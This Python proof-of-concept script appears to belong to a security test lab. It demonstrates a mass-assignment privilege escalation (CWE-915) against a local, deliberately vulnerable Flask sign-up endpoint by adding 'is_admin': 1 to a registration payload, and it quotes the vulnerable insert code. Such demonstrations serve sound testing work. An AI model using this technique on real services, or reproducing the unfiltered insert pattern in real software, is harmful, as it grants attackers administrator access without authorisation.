"""
Attack #2 — MASS ASSIGNMENT / PRIVILEGE ESCALATION AT SIGNUP  (CWE-915)
Target: POST /register on the vulnerable Flask app (http://127.0.0.1:5000)

Premise
-------
/register trusts the client JSON wholesale:

    cols = ", ".join(data.keys())
    _conn.execute(f"INSERT INTO users ({cols}) VALUES (...)", data.values())

There is no allowlist of which fields a signup may set. The `is_admin`
column is therefore client-settable. Anyone who adds "is_admin": 1 to the
registration payload creates an ADMINISTRATOR account for themselves — no
approval, no verification, no existing privilege required.

What this script proves
-----------------------
It registers two accounts against a fresh instance:
    1. an honest signup (no is_admin field)      -> normal user
    2. a malicious signup with "is_admin": 1      -> admin user
then logs into both and reads back the is_admin flag the server assigned.
The malicious account comes back is_admin=true: full privilege escalation
from an unauthenticated signup request.

Runs unmodified against a fresh instance.
"""

import requests

BASE = "http://127.0.0.1:5000"


def register(payload):
    return requests.post(f"{BASE}/register", json=payload)


def complete_verification(email):
    """If the target uses email verification (hardened build), finish it the
    way a real user would: read our OWN inbox and follow the link. The
    vulnerable build has no verification step, so this does nothing there.
    Needs HARNESS_EXPOSE_TOKENS=1 on the hardened build to see the token."""
    mail = (requests.get(f"{BASE}/outbox").json() or {}).get(email) or {}
    if mail.get("kind") == "verify" and mail.get("token"):
        requests.post(f"{BASE}/verify-email", json={"token": mail["token"]})


def login(email, password):
    return requests.post(f"{BASE}/login", json={"email": email, "password": password})


def main():
    print("=" * 68)
    print("ATTACK #2 - Mass assignment: self-grant admin at signup")
    print("Target:", BASE)
    print("=" * 68)

    # --- Control: an honest registration, no privilege fields -------------
    honest = {"username": "honest_user", "email": "honest@demo.example", "password": "honest-password-123"}
    r = register(honest)
    print(f"\n[*] Honest signup   -> HTTP {r.status_code}: {r.text.strip()}")

    # --- Attack: same shape, plus the forbidden field ---------------------
    evil = {
        "username": "mallory",
        "email": "mallory@evil.example",
        "password": "mallory-password-456",
        "is_admin": 1,          # <-- the whole attack is this one extra key
    }
    r = register(evil)
    print(f"[*] Malicious signup-> HTTP {r.status_code}: {r.text.strip()}")
    print("    (payload carried \"is_admin\": 1)")

    # Hardened build: accounts are live only after email verification.
    complete_verification(honest["email"])
    complete_verification(evil["email"])

    # --- Read back what the server actually granted -----------------------
    lh = login(honest["email"], honest["password"]).json()
    lm = login(evil["email"], evil["password"]).json()

    print("\n[*] Logging in to read the server-assigned privilege level:")
    print(f"    honest_user is_admin = {lh.get('is_admin')}")
    print(f"    mallory     is_admin = {lm.get('is_admin')}")

    print("\n" + "-" * 68)
    if lm.get("is_admin") is True and lh.get("is_admin") is False:
        print("[+] ATTACKER GAIN - unauthenticated signup produced an ADMIN account.")
        print("    The honest account is a normal user; only the payload differed.")
        print("    Privilege escalation with zero prior access. (CWE-915)")
    elif lm.get("is_admin") is False:
        print("[-] Escalation did NOT occur - mallory logged in as a normal user;")
        print("    the is_admin key was ignored.")
    else:
        print("[?] Could not log in as mallory, so the privilege check never ran.")
        print("    Against the hardened build, run it with HARNESS_EXPOSE_TOKENS=1 so")
        print("    the verification link can be followed.")
    print("-" * 68)


if __name__ == "__main__":
    main()
